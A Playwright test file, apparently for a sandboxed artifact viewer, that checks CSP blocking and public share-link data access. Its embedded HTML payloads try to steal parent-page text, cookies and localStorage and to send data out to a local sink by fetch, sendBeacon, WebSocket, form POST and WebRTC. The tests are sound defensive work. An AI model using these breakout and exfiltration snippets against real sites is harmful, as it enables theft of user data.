// ---------------------------------------------------------------------------
// S5.3: S1.2 again with keeps_data=true and WITHOUT CDN sites
// ---------------------------------------------------------------------------

test.describe("S5.3 — /frame/data drops CDN sites and blocks every S1.2 breakout", () => {
  const OWN_DATA: TestArtifactData = {
    makers: [],
    may_write_shared: true,
  };

  test("response headers on /frame/data omit cdnjs and jsdelivr, and CDN tags are blocked by CSP", async ({
    page,
  }) => {
    const resp = await page.request.get(`${harness.viewOrigin}/frame/data`);
    expect(resp.status()).toBe(200);
    const csp = resp.headers()["content-security-policy"] ?? "";
    expect(csp).not.toContain("cdnjs.cloudflare.com");
    expect(csp).not.toContain("cdn.jsdelivr.net");
    expect(csp).toContain(`script-src 'unsafe-inline' 'unsafe-eval' blob: ${harness.viewOrigin}/lib/`);
    expect(csp).toContain("connect-src 'none'");

    const source = `<!doctype html><html><head>
      <link rel="stylesheet" href="https://cdn.jsdelivr.net/npm/bootstrap/dist/css/bootstrap.min.css">
    </head><body>
      <script src="https://cdnjs.cloudflare.com/ajax/libs/d3/7.9.0/d3.min.js"></script>
      <pre id="done">pending</pre>
      <script>
        var blocked = [];
        document.addEventListener("securitypolicyviolation", function(e) {
          blocked.push(e.blockedURI);
        });
        setTimeout(function() {
          document.getElementById("done").textContent = "cdn-blocked:" + blocked.length + "|d3=" + typeof window.d3;
        }, 500);
      </script>
    </body></html>`;

    // Track whether any CDN request ever received a response (Chromium emits
    // `request` before CSP aborts it with ERR_BLOCKED_BY_CSP).
    const externalCdnResponses: string[] = [];
    page.on("response", (res) => {
      if (res.url().includes("cdnjs.cloudflare.com") || res.url().includes("cdn.jsdelivr.net")) {
        externalCdnResponses.push(res.url());
      }
    });

    makeDataArtifact("s53-cdn", "html", source, OWN_DATA, "CDN blocked");
    await openArtifact(page, "s53-cdn");
    await expect(innerArtifactFrame(page).locator("#done")).toContainText("|d3=undefined");
    expect(externalCdnResponses).toEqual([]);
    // Viewer surfaces a clear notice when keeps_data blocks outside script/style loads.
    await expect(page.getByRole("alert")).toContainText(
      "Artifacts that keep data cannot load anything from outside.",
    );
  });

  test("blocks fetch, XHR, sendBeacon, EventSource, images, CSS, WebSocket, navigation, popups, downloads and API access on /frame/data", async ({
    page,
    context,
  }, testInfo) => {
    const sink = harness.sinkOrigin;
    const wsUrl = `ws://127.0.0.1:${harness.sinkPort}/ws`;
    const secretUrl = `${harness.appOrigin}/api/secret`;
    const stunUrl = `stun:127.0.0.1:${harness.udpPort}`;
    const tcpOrigin = `http://127.0.0.1:${harness.tcpProbePort}`;

    let popupOpened = false;
    let downloadFired = false;
    context.on("page", () => {
      popupOpened = true;
    });
    page.on("download", () => {
      downloadFired = true;
    });

    const source = `<!doctype html><html><head>
      <link rel="stylesheet" href="${sink}/s53.css">
      <link rel="dns-prefetch" href="${sink}">
      <link rel="preconnect" href="${tcpOrigin}">
      <style>.bg { background-image: url(${sink}/bg.png); }</style>
    </head><body>
      <img src="${sink}/img.png" alt="">
      <div class="bg"></div>
      <a id="dl" download="evil.txt" href="data:text/plain,evil">dl</a>
      <pre id="out">pending</pre>
      <script>
        (async function() {
          var leak = {};
          try { leak.parent = window.parent.document.body.innerText; } catch (e) { leak.parent = "BLOCKED"; }
          try { leak.top = window.top.document.body.innerText; } catch (e) { leak.top = "BLOCKED"; }
          try { leak.cookie = document.cookie || "EMPTY"; } catch (e) { leak.cookie = "BLOCKED"; }
          try { leak.ls = window.localStorage.getItem("reef-secret") || "EMPTY"; } catch (e) { leak.ls = "BLOCKED"; }
          try { await fetch(${JSON.stringify(secretUrl)}, { credentials: "include" }); } catch (e) {}
          try { await fetch(${JSON.stringify(sink + "/fetch")}, { method: "POST", body: "x" }); } catch (e) {}
          try { navigator.sendBeacon(${JSON.stringify(sink + "/beacon")}, "x"); } catch (e) {}
          try { new EventSource(${JSON.stringify(sink + "/sse")}); } catch (e) {}
          try { new WebSocket(${JSON.stringify(wsUrl)}); } catch (e) {}
          try { window.open(${JSON.stringify(sink + "/popup")}); } catch (e) {}
          try { window.top.location.href = ${JSON.stringify(sink + "/top")}; } catch (e) {}
          try { document.getElementById("dl").click(); } catch (e) {}
          // WebRTC probe (known CSP exception, mitigated by S5.7 ask-first).
          var rtcError = null;
          try {
            var pc = new RTCPeerConnection({ iceServers: [{ urls: ${JSON.stringify(stunUrl)} }] });
            pc.createDataChannel("p");
            await pc.setLocalDescription(await pc.createOffer());
            await new Promise(function(r) { setTimeout(r, 600); });
            pc.close();
          } catch (e) { rtcError = String(e); }
          leak.rtcError = rtcError;
          document.getElementById("out").textContent = JSON.stringify(leak);
        })();
      </script>
    </body></html>`;

    makeDataArtifact("s53-breakout", "html", source, OWN_DATA, "S5.3 breakout");
    await openArtifact(page, "s53-breakout");
    const inner = innerArtifactFrame(page);
    await expect(inner.locator("#out")).not.toHaveText("pending");
    const leak = JSON.parse((await inner.locator("#out").textContent()) ?? "{}");
    expect(leak.parent).toBe("BLOCKED");
    expect(leak.top).toBe("BLOCKED");
    expect(leak.cookie).not.toContain("top-secret-cookie");
    expect(leak.ls).not.toContain("ls-secret-value");

    await page.waitForTimeout(300);
    console.log(
      `[S5.3 probe] engine=${testInfo.project.name} sinkHttp=${harness.sinkRequests.length} sinkWs=${harness.sinkWsUpgrades.length} udpPackets=${harness.udpPackets.length} tcpConns=${harness.tcpProbeConnections}`,
    );
    expect(harness.sinkRequests).toEqual([]);
    expect(harness.sinkWsUpgrades).toEqual([]);
    expect(harness.secretApiCalls).toEqual([]);
    expect(popupOpened).toBe(false);
    expect(downloadFired).toBe(false);
    expect(page.url()).toContain("/artifact/s53-breakout");
  });

  test("blocks form submission to an outside host on /frame/data", async ({ page, context }) => {
    const sink = harness.sinkOrigin;
    makeDataArtifact(
      "s53-form",
      "html",
      `<!doctype html><html><body>
        <form id="f" action="${sink}/form" method="POST"><input name="secret" value="leak"></form>
        <script>
          console.log("s53-form-submitting");
          document.getElementById("f").submit();
        </script>
      </body></html>`,
      OWN_DATA,
      "S5.3 form",
    );
    const attempt = page.waitForEvent("console", (msg) => msg.text() === "s53-form-submitting");
    await openArtifact(page, "s53-form");
    await attempt;
    await page.waitForTimeout(600);
    expect(harness.sinkRequests).toEqual([]);
    expect(context.pages().length).toBe(1);
    expect(page.url()).toContain("/artifact/s53-form");
  });
});

// ---------------------------------------------------------------------------
// Public /a link page with keeps_data (shows: true vs shows: false)
// ---------------------------------------------------------------------------

test.describe("Public /a link page with saved data", () => {
  const LINK_HTML = `<!doctype html><html><body>
    <pre id="out">pending</pre>
    <script>
      (async function() {
        var r = {};
        try { r.a = await window.storage.get("a", true); } catch (e) { r.a = "ERR:" + e.message; }
        try { r.b = await window.storage.get("b", true); } catch (e) { r.b = "ERR:" + e.message; }
        try { r.list = await window.storage.list("", true); } catch (e) { r.list = "ERR:" + e.message; }
        try { r.personal = await window.storage.get("a", false); } catch (e) { r.personal = "ERR:" + e.message; }
        try { r.write = await window.storage.set("a", "hack", true); } catch (e) { r.write = "ERR:" + e.message; }
        document.getElementById("out").textContent = JSON.stringify(r);
      })();
    </script>
  </body></html>`;

  test("shows_data=true fetches /api/shared/link/data once with no cookie/referer and refuses writes and personal reads", async ({
    page,
  }) => {
    const token = "tok_public_data_secret_987654";
    harness.shareLinks.set(token, {
      token,
      title: "Public tracker",
      description: "Shared entries",
      kind: "html",
      source: LINK_HTML,
      version: 3,
      created_at: "2026-12-24T10:00:00Z",
      data: { shows: true },
      sharedItems: { a: "alpha", b: "beta" },
    });

    await page.goto(`${harness.appOrigin}/a#${token}`);
    await expect(page.locator("h1.share-title")).toHaveText("Public tracker");
    await expect(page.getByText(/This page shows saved shared data/)).toBeVisible();
    // No consent prompt on public links.
    expect(await page.getByRole("button", { name: "Allow" }).count()).toBe(0);

    const inner = innerArtifactFrame(page);
    await expect(inner.locator("#out")).not.toHaveText("pending");
    const r = JSON.parse((await inner.locator("#out").textContent()) ?? "{}");
    expect(r.a).toEqual({ key: "a", value: "alpha", shared: true });
    expect(r.b).toEqual({ key: "b", value: "beta", shared: true });
    expect(r.list).toEqual({ keys: ["a", "b"], prefix: "", shared: true });
    expect(r.personal).toContain("ERR:");
    expect(r.write).toContain("ERR:");

    // Fetched /api/shared/link/data ONCE for all 3 read calls, with no cookie or Referer, and token never in any URL.
    expect(harness.linkDataRequests.length).toBe(1);
    expect(harness.linkDataRequests[0]).toEqual({
      token,
      version: 3,
      cookie: "",
      referer: "",
    });
    expect(harness.frameRequests).toEqual(["/frame/data"]);
    expect(harness.allMainRequests.some((req) => req.url.includes(token) || req.referer.includes(token))).toBe(
      false,
    );
  });

  test("a failed answer is tried again, odd keys survive, and a newer version offers to reload", async ({
    page,
  }) => {
    const token = "tok_public_retry_456789";
    const link = {
      token,
      title: "Retry tracker",
      description: "Shared entries",
      kind: "html" as const,
      source: `<!doctype html><html><body>
        <pre id="out">ready</pre><button id="read" type="button">Read</button>
        <script>
          document.getElementById("read").onclick = function() {
            window.storage.get("__proto__", true).then(
              function(v) { document.getElementById("out").textContent = "OK:" + (v && v.value); },
              function(e) { document.getElementById("out").textContent = "ERR:" + e.message; }
            );
          };
        </script>
      </body></html>`,
      version: 1,
      created_at: "2026-12-24T10:00:00Z",
      data: { shows: true },
      sharedItems: JSON.parse('{"__proto__": "kept"}') as Record<string, string>,
    };
    harness.shareLinks.set(token, link);
    await page.goto(`${harness.appOrigin}/a#${token}`);
    const inner = innerArtifactFrame(page);
    harness.nextDataError = { status: 500, error: "unavailable", detail: "" };
    await inner.locator("#read").click();
    await expect(inner.locator("#out")).toContainText("ERR:");
    await inner.locator("#read").click();
    await expect(inner.locator("#out")).toHaveText("OK:kept");

    await page.reload();
    await expect(inner.locator("#out")).toHaveText("ready");
    harness.shareLinks.set(token, { ...link, version: 2 });
    await inner.locator("#read").click();
    await expect(inner.locator("#out")).toContainText("newer version");
    await page.getByRole("button", { name: "Reload" }).click();
    await expect(page.locator(".artifact-data-conflict")).toHaveCount(0);
    // Wait for the new version before looking inside: Chromium ends a read of the
    // old frame with "page closed" when the page takes that frame away.
    await expect(page.locator(".share-meta")).toContainText("v2");
    await expect(inner.locator("#out")).toHaveText("ready");
    await inner.locator("#read").click();
    await expect(inner.locator("#out")).toHaveText("OK:kept");
  });

  test("shows_data=false makes no /api/shared/link/data request and rejects all storage calls", async ({
    page,
  }) => {
    const token = "tok_public_hidden_123456";
    harness.shareLinks.set(token, {
      token,
      title: "Hidden data tracker",
      description: "No shared data",
      kind: "html",
      source: LINK_HTML,
      version: 1,
      created_at: "2026-12-24T10:00:00Z",
      data: { shows: false },
      sharedItems: { a: "secret-team-data" },
    });

    await page.goto(`${harness.appOrigin}/a#${token}`);
    await expect(page.locator("h1.share-title")).toHaveText("Hidden data tracker");
    await expect(page.getByText(/Saved data is not shared on this link/)).toBeVisible();

    const inner = innerArtifactFrame(page);
    await expect(inner.locator("#out")).not.toHaveText("pending");
    const r = JSON.parse((await inner.locator("#out").textContent()) ?? "{}");
    expect(r.a).toContain("ERR:");
    expect(r.list).toContain("ERR:");
    expect(r.personal).toContain("ERR:");
    expect(r.write).toContain("ERR:");
    expect(harness.linkDataRequests).toEqual([]);
    expect(harness.frameRequests).toEqual(["/frame/data"]);
  });
});
